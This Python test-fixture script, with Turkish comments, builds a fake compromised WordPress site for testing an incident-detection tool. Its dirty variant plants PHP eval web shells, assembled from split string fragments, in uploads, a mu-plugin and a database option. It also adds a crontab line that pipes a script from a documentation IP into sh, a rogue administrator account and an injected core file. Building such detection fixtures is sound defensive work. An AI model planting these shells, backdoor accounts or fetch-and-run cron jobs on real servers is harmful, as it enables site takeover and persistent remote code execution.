#!/usr/bin/env python3
"""olay_fixture.py — v2.15.0 olay izi kipi (olay_oynat.py) icin SAHTE + ANONIM wp-content fixture kurucusu: `temiz` / `kirli` agac + dump + crontab + sagalama listesi.
Gercek site adi, gunluk, IP, kisi verisi YOK: alan `example.test`, IP'ler dokumantasyon araliklari, kanarya dizgeleri `CANARY_*`. Dosyalar bir `kok` dizinine yazilir (cagiran: calisma_yeri.gecici_dizin).
Her alt denetim (a-core a-uploads a-plugins a-recent b-mu c-wpcron c-crontab d-options d-admins) icin kirli agacta TAM BIR isaret vardir. Yalniz standart kutuphane."""
import hashlib
import os
import time
from pathlib import Path

ESKI = time.mktime((2026, 1, 1, 12, 0, 0, 0, 0, -1))
YENI = time.mktime((2026, 9, 10, 12, 0, 0, 0, 0, -1))
SINCE = "2026-09-01"
KANARYA = ("CANARY_SHELL_KEY", "CANARY_MU_KEY", "CANARY_FAKE_PLUGIN_BODY", "CANARY_LOGIN", "CANARY_FIRST", "CANARY_CRON", "Q0FOQVJZX0I2NA", "owner@example.test", "$P$BCANARYHASH")
HEADER = "<?php\n/* Plugin Name: {} */\n{}\n"
SESSIZ = "<?php\n// Silence is golden.\n"
# v2.16.1 Y3: sentetik shell metni (uc yerde: uploads x.php, mu-plugin, dump secenek degeri) PARCALI tutulur (dosyada birlesik dizgi YOK, yalniz kur() calisirken `kok` altinda birlesir); denetim: sabit_kapisi.py
SHELL_PARCALARI = (("<?php ", "@ev", "al(ba", "se64_dec", "ode($_PO", "ST['CANARY_SHELL_KEY", "']));\n"), ("<?php\n", "@ev", "al(ba", "se64_dec", "ode($_REQ", "UEST['CANARY_MU_KEY", "']));\n"), ("<?php ", "ev", "al($_GE", "T[c]); ?>"))


def _yaz(kok, yol, icerik, zaman=ESKI):
    p = Path(kok) / yol
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(icerik.encode("utf-8"))
    os.utime(p, (zaman, zaman))


def _cron_secenegi(kancalar):
    """WP `cron` seçeneginin PHP-serilestirilmis hali (anahtar = 32 karakter)."""
    ic = ""
    for i, h in enumerate(kancalar):
        ic += f'i:{1790000000 + i * 100};a:1:{{s:{len(h)}:"{h}";a:1:{{s:32:"{"a" * 32}";a:3:{{s:8:"schedule";s:5:"daily";s:4:"args";a:0:{{}}s:8:"interval";i:86400;}}}}}}'
    return f'a:{len(kancalar) + 1}:{{{ic}s:7:"version";i:2;}}'


def _dump(kirli):
    kancalar = ["wp_version_check", "my_plugin_daily"] + (["wp_cache_flush_a1b2c3"] if kirli else [])
    secenek = ["(1,'siteurl','http://example.test','yes')", f"(2,'cron','{_cron_secenegi(kancalar)}','yes')", "(3,'_transient_feed_ab12','a:1:{s:3:\"foo\";s:3:\"bar\";}','no')"]
    if kirli:
        secenek += [f"(4,'_transient_feed_zz99','{'Q0FOQVJZX0I2NA' * 30}','no')", "(5,'tema_ayar_kodu','" + "".join(SHELL_PARCALARI[2]) + "','yes')"]
    kullanici = ["(1,'canary_login','$P$BCANARYHASH','canary_login','owner@example.test','','2026-01-02 03:04:05','',0,'CANARY_LOGIN')"]
    meta = ["(1,1,'wp_capabilities','a:1:{s:13:\"administrator\";b:1;}')", "(2,1,'first_name','CANARY_FIRST')"]
    if kirli:
        kullanici.append("(2,'ek_yonetici','$P$BCANARYHASH','ek','ek@example.test','','2026-09-12 01:02:03','',0,'ek')")
        meta.append("(3,2,'wp_capabilities','a:1:{s:13:\"administrator\";b:1;}')")
    return ("-- anonymous fixture dump\nCREATE TABLE `wp_options` (`option_id` bigint);\nINSERT INTO `wp_options` VALUES " + ",".join(secenek) + ";\n"
            "CREATE TABLE `wp_users` (`ID` bigint);\nINSERT INTO `wp_users` VALUES " + ",".join(kullanici) + ";\n"
            "CREATE TABLE `wp_usermeta` (`umeta_id` bigint);\nINSERT INTO `wp_usermeta` VALUES " + ",".join(meta) + ";\n")


def _crontab(kirli):
    s = ("# m h dom mon dow command\n*/15 * * * * /usr/bin/php /home/example/public_html/wp-cron.php >/dev/null 2>&1\n"
         "0 3 * * * wget -q -O - https://example.test/wp-cron.php?doing_wp_cron >/dev/null 2>&1\n")
    if kirli:
        s += "* * * * * curl -s http://198.51.100.9/CANARY_CRON.sh | sh\n*/5 * * * * php /home/example/public_html/wp-content/uploads/.cache.php\n"
    return s


def kur(kok, kirli):
    """`kok/site` altina sahte WordPress agaci + `kok/dis` altina checksums/dump/crontab yazar. Donus: env sozlugu (olay-izi.sh girdileri) ve tam girdi (hepsi verilmis)."""
    site, dis = Path(kok) / "site", Path(kok) / "dis"
    temiz = {"wp-includes/version.php": "<?php $wp_version = '9.9.9';\n", "wp-includes/update.php": "<?php add_action('wp_version_check', 'x');\n",
             "wp-content/plugins/index.php": SESSIZ, "wp-content/plugins/good-plugin/good-plugin.php": HEADER.format("Good Plugin", "add_action('my_plugin_daily', 'gp_run');"),
             "wp-content/mu-plugins/site-tweaks.php": HEADER.format("Site Tweaks", "add_filter('the_title', 'trim');"), "wp-content/uploads/index.php": SESSIZ,
             "wp-content/uploads/2026/01/photo.jpg": "JPEGDATA-not-php", "wp-content/themes/t/functions.php": "<?php\nadd_theme_support('title-tag');\n"}
    liste = "".join(f"{hashlib.md5(v.encode()).hexdigest()}  {y}\n" for y, v in temiz.items() if y.startswith("wp-includes/"))
    for y, v in temiz.items():
        _yaz(site, y, v)
    if kirli:
        _yaz(site, "wp-includes/version.php", "<?php $wp_version = '9.9.9'; /* injected */\n")
        _yaz(site, "wp-content/uploads/2026/09/x.php", "".join(SHELL_PARCALARI[0]))
        _yaz(site, "wp-content/plugins/wp-cache-x/x.php", "<?php echo 'CANARY_FAKE_PLUGIN_BODY';\n")
        _yaz(site, "wp-content/mu-plugins/object-cache-helper.php", "".join(SHELL_PARCALARI[1]))
        _yaz(site, "wp-content/themes/t/functions.php", "<?php\nadd_theme_support('title-tag');\n", YENI)
    for ad, icerik in (("checksums.txt", liste), ("dump.sql", _dump(kirli)), ("crontab.txt", _crontab(kirli))):
        (dis).mkdir(parents=True, exist_ok=True)
        (dis / ad).write_bytes(icerik.encode("utf-8"))
    tam = {"ROOT": site.as_posix(), "CHECKSUMS": (dis / "checksums.txt").as_posix(), "SINCE": SINCE, "DUMP": (dis / "dump.sql").as_posix(),
           "CRON": (dis / "crontab.txt").as_posix(), "EXPECTED_ADMINS": "1"}
    return tam


def yalniz_kok(env):
    """Isteğe bağlı girdilerin HİÇBİRİ verilmemiş hali (ÖLÇÜLEMEDİ fixture'ı)."""
    return {"ROOT": env["ROOT"]}
